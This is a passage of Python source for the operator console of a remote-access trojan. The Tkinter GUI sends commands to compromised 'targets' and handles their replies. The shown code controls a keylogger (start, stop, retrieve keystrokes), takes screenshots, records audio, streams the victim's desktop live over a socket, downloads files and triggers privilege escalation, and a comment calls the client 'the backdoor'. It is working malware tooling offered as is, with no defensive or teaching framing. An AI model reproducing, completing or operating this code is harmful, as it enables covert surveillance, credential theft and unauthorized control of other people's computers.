        self.log_message("📷 Taking screenshot...", "info")
    
    def record_audio(self):
        duration = simpledialog.askinteger("Audio Recording", 
                                          "Enter recording duration (seconds):",
                                          parent=self.master,
                                          minvalue=1, maxvalue=60)
        if duration:
            self.send_command("record_audio", str(duration))
            self.log_message(f"🎙️ Recording audio for {duration} seconds...", "info")

    # --- Keylogger Methods ---
    def start_keylogger(self):
        """Start keylogger on target"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        self.send_command("start_keylogger")
        self.log_message("▶️ Starting keylogger...", "warning")

    def stop_keylogger(self):
        """Stop keylogger on target"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        self.send_command("stop_keylogger")
        self.log_message("⏹️ Stopping keylogger...", "info")

    def get_keylog(self):
        """Get captured keystrokes from target"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        self.send_command("get_keylog")
        self.log_message("📄 Retrieving captured keystrokes...", "info")

    def keylog_status(self):
        """Get keylogger status from target"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        self.send_command("keylog_status")
        self.log_message("📊 Checking keylogger status...", "info")

    # --- Communication Helpers ---
    def reliable_send(self, target, data):
        jsondata = json.dumps(data)
        target.send(jsondata.encode())

    def reliable_recv(self, target):
        data = ''
        while True:
            try:
                data = data + target.recv(1024).decode().rstrip()
                return json.loads(data)
            except ValueError:
                continue

    def download_file(self, target, file_name):
        try:
            with open(file_name, 'wb') as f:
                target.settimeout(10) # Longer timeout for first chunk
                chunk = target.recv(4096)
                target.settimeout(1)
                while chunk:
                    f.write(chunk)
                    try:
                        chunk = target.recv(4096)
                    except socket.timeout:
                        break
            self.log_message(f"✅ Download complete: {file_name}", "success")
        finally:
             target.settimeout(None)

    # --- Command Handling ---
    def handle_response(self, target, client_id, payload):
        command = payload.get('command')
        args = payload.get('args')
        try:
            if command == 'quit':
                # This will be handled on the client side, we just clean up here
                return 
            elif command == 'clear':
                self.log_area.configure(state='normal')
                self.log_area.delete('1.0', tk.END)
                self.log_area.configure(state='disabled')
            elif command == 'cd':
                pass # No response needed
            elif command == 'download':
                self.download_file(target, args)
            elif command == 'upload':
                # Server receives the file from the backdoor
                pass # Placeholder for server-side upload logic
            elif command == 'screenshot':
                file_name = f'screenshot_{client_id.replace(":", "_")}_{self.screenshot_count}.png'
                self.download_file(target, file_name)
                self.screenshot_count += 1
            elif command == 'record_audio':
                file_name = f'audio_{client_id.replace(":", "_")}_{self.audio_count}.wav'
                self.download_file(target, file_name)
                self.audio_count += 1
            elif command == 'escalate':
                # Just wait for response - new connection will appear as a separate client
                result = self.reliable_recv(target)
                if result is not None:
                    self.log_message(result, "warning")
            elif command == 'run_elevated':
                result = self.reliable_recv(target)
                if result is not None:
                    self.log_message(result, "warning")
            elif command == 'test_escalation':
                result = self.reliable_recv(target)
                if result is not None:
                    self.log_message(result, "warning")
            elif command in ['start_keylogger', 'stop_keylogger', 'get_keylog', 'keylog_status']:
                # Handle keylogger commands
                result = self.reliable_recv(target)
                if result is not None:
                    if 'successfully' in result or 'Status:' in result:
                        self.log_message(result, "success")
                    elif 'keystrokes:' in result:
                        self.log_message(result, "info")
                    else:
                        self.log_message(result, "warning")
            else:
                result = self.reliable_recv(target)
                if result is not None:
                    self.log_message(result)
        except (socket.error, json.JSONDecodeError, BrokenPipeError, ConnectionResetError) as e:
            self.log_message(f"❌ Communication error with {client_id}: {e}", "error")
            self.remove_client(client_id)

    def send_command(self, command_str, args=None):
        if not self.current_target:
            self.log_message("⚠️ No target selected. Please select a target from the list.", "warning")
            return
        
        payload = {'command': command_str}
        if args:
            payload['args'] = args

        log_display = f"{command_str} {args}" if args else command_str
        self.log_message(f"➤ {log_display}")
        
        target_to_use = self.current_target
        client_id_to_use = self.current_client_id

        try:
            self.reliable_send(target_to_use, payload)
        except Exception as e:
            self.log_message(f"❌ Failed to send command to {client_id_to_use}: {e}", "error")
            self.remove_client(client_id_to_use)
            return
        
        # Don't wait for a response for commands that don't send one.
        if command_str not in ['start_stream', 'stop_stream']:
            response_thread = threading.Thread(
                target=self.handle_response, 
                args=(target_to_use, client_id_to_use, payload), 
                daemon=True
            )
            response_thread.start()
        
        if command_str == 'quit':
            self.remove_client(client_id_to_use)


    def send_command_event(self, event=None):
        cmd = self.cmd_entry.get()
        if cmd:
            self.cmd_entry.delete(0, tk.END)
            # Simple commands from the entry box
            parts = cmd.split(' ', 1)
            command_str = parts[0]
            args = parts[1] if len(parts) > 1 else None
            self.send_command(command_str, args)

    def toggle_stream(self):
        # If stream is in a transitional state, do nothing.
        if self.stream_busy:
            self.log_message("⏳ Stream is busy. Please wait.", "warning")
            return

        if not self.current_target:
            self.log_message("⚠️ No target selected for streaming.", "warning")
            return

        if self.stream_active:
            self.stop_stream_logic()
        else:
            self.start_stream_logic()

    def start_stream_logic(self):
        # Check if a stream is already active
        if self.stream_active:
            self.log_message("⚠️ Stream is already active. Please stop the current stream first.", "warning")
            return

        # Use the configured static IP for the stream address.
        stream_address = f"{STATIC_IP}:5556"
        self.log_message(f"🎬 Starting live stream on {stream_address}", "info")

        self.stream_active = True
        self.stream_busy = True 
        self.stream_button.config(text="⏳ Connecting...", bg=self.colors["accent_warning"])
        
        # CRITICAL FIX: Create a unique token for this specific streaming session.
        self.stream_token = object()
        
        # Empty the queue of any stale messages (like 'None') from a previous run.
        while not self.video_queue.empty():
            try:
                self.video_queue.get_nowait()
            except queue.Empty:
                break

        # Create the OpenCV window here, on the main thread, before starting other threads.
        window_name = f"Live Stream - {self.current_client_id}"
        cv2.namedWindow(window_name, cv2.WINDOW_NORMAL)
        cv2.resizeWindow(window_name, 1280, 720)

        # Start the network thread to receive frames
        stream_thread = threading.Thread(target=self.receive_stream, daemon=True)
        stream_thread.start()
        
        # Start the GUI update loop to display frames
        self.master.after(100, self.update_stream_window)
        
        # Send the command to the client AFTER starting our listeners
        self.send_command("start_stream", args=stream_address)

    def stop_stream_logic(self):
        """This function is ONLY for when the user clicks the 'Stop Stream' button."""
        if self.stream_active:
            self.log_message("🛑 Stopping live stream...", "info")
            self.stream_busy = True # Lock the button
            self.stream_button.config(text="⏳ Stopping...", bg=self.colors["accent_warning"])
            self.stream_active = False
            # Send stop command to client
            self.send_command("stop_stream", None)
            # The running threads will detect this flag change and terminate.
        else:
            self.log_message("⚠️ No active stream to stop.", "warning")

    def receive_stream(self):
        """Network thread: Connects to the client, receives frame data, and puts it in the video_queue."""
        stream_server = None
        conn = None
        try:
            stream_server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            stream_server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            stream_server.bind(('0.0.0.0', 5556))
            stream_server.listen(1)
            self.log_message("📡 Stream server listening on port 5556...", "info")
            
            conn, _ = stream_server.accept()
            self.log_message("✅ Stream connection established.", "success")
            self.master.after(0, lambda: self.stream_button.config(text="🛑 Stop Stream", 
                                                                  bg=self.colors["accent_danger"]))
            self.stream_busy = False # Unlock button now that connection is live

            payload_size = struct.calcsize(">L")
            data = b""

            while self.stream_active:
                while len(data) < payload_size:
                    packet = conn.recv(4096)
                    if not packet or not self.stream_active: break
                    data += packet
                if not self.stream_active: break

                packed_msg_size = data[:payload_size]
                data = data[payload_size:]
                msg_size = struct.unpack(">L", packed_msg_size)[0]

                while len(data) < msg_size:
                    data += conn.recv(4096)
                
                frame_data = data[:msg_size]
                data = data[msg_size:]
                self.video_queue.put(frame_data) # Put raw frame data onto the queue
        
        except Exception as e:
            if self.stream_active:
                self.log_message(f"❌ Stream network error: {e}", "error")
        finally:
            self.log_message("📡 Closing stream connection...", "info")
            if conn: conn.close()
            if stream_server: stream_server.close()
            # Signal the GUI thread that THIS SPECIFIC stream is over by putting its unique token.
            self.video_queue.put(self.stream_token)

    def update_stream_window(self):
        """GUI thread: Creates/updates the OpenCV window with frames from the video_queue."""
        window_name = f"Live Stream - {self.current_client_id}"

        try:
            # Pull a frame from the queue without blocking
            frame_data = self.video_queue.get_nowait()

            # Check if the received item is the token for the CURRENT stream session.
            if frame_data is self.stream_token: 
                self.final_stream_cleanup(window_name)
                return # This is the ONLY way the GUI loop stops.

            # The window is now guaranteed to exist, so we can just show the frame.
            frame = cv2.imdecode(np.frombuffer(frame_data, dtype=np.uint8), cv2.IMREAD_COLOR)
            if frame is not None:
                cv2.imshow(window_name, frame)
            
            # Check for window closure or 'q' key press
            key = cv2.waitKey(1) & 0xFF
            if key == ord('q') or cv2.getWindowProperty(window_name, cv2.WND_PROP_VISIBLE) < 1:
                self.stop_stream_logic() # Just signal the stop, don't cleanup here.

        except queue.Empty:
            # This is normal, just means no new frame has arrived yet.
            pass
        
        # Reschedule the next GUI update. The loop is only stopped when 'None' is received.
        self.master.after(20, self.update_stream_window)

    def final_stream_cleanup(self, window_name):
        """GUI thread: Final cleanup of UI and OpenCV windows."""
        self.log_message("🎬 Stream ended.", "info")
        
        try:
            cv2.destroyWindow(window_name)
            # Process any lingering events
            for _ in range(5):
                cv2.waitKey(1)
        except:
            pass
        
        self.stream_active = False
        self.stream_busy = False
        self.stream_button.config(text="🖥️ Live Desktop", bg=self.colors["accent_success"])
        
        # Empty the queue of any old frames before the next run
        while not self.video_queue.empty():
            try:
                self.video_queue.get_nowait()
            except queue.Empty:
                break

    def force_reset_stream_state(self):
        """Force reset the streaming state and clean up all resources."""
        self.log_message("🔄 Force resetting stream state...", "warning")
        self.stream_active = False
        
        # Simple cleanup
        try:
            cv2.destroyAllWindows()
            cv2.waitKey(100)
        except:
            pass
        
        # Reset UI
        self.stream_button.config(text="🖥️ Live Desktop", bg=self.colors["accent_success"])
        self.log_message("✅ Stream state reset complete.", "success")

    def test_opencv_display(self):
        """Test if OpenCV can create and display windows properly on this system."""
        self.log_message("🔍 Testing OpenCV display capability...", "info")
        try:
            # Check if DISPLAY environment variable is set (Linux)
            if platform.system() == "Linux":
                display = os.environ.get('DISPLAY')
                self.log_message(f"💻 DISPLAY environment variable: {display}", "info")
                if not display:
                    self.log_message("⚠️ WARNING: No DISPLAY variable set!", "warning")
                    return False
            
            # Try to create a test window
            test_window = "OpenCV_Test_Window"
            test_frame = np.zeros((200, 400, 3), dtype=np.uint8)
            cv2.putText(test_frame, "OpenCV Test", (100, 100), 
                       cv2.FONT_HERSHEY_SIMPLEX, 1, (0, 255, 0), 2)
            
            cv2.namedWindow(test_window, cv2.WINDOW_NORMAL)
            cv2.imshow(test_window, test_frame)
            cv2.waitKey(2000)  # Display for 2 seconds
            cv2.destroyWindow(test_window)
            cv2.waitKey(100)
            
            self.log_message("✅ OpenCV display test successful!", "success")
            return True
            
        except Exception as e:
            self.log_message(f"❌ OpenCV display test failed: {e}", "error")
            return False

if __name__ == '__main__':
    root = tk.Tk()
    app = MultiClientServerGUI(root)
    root.mainloop()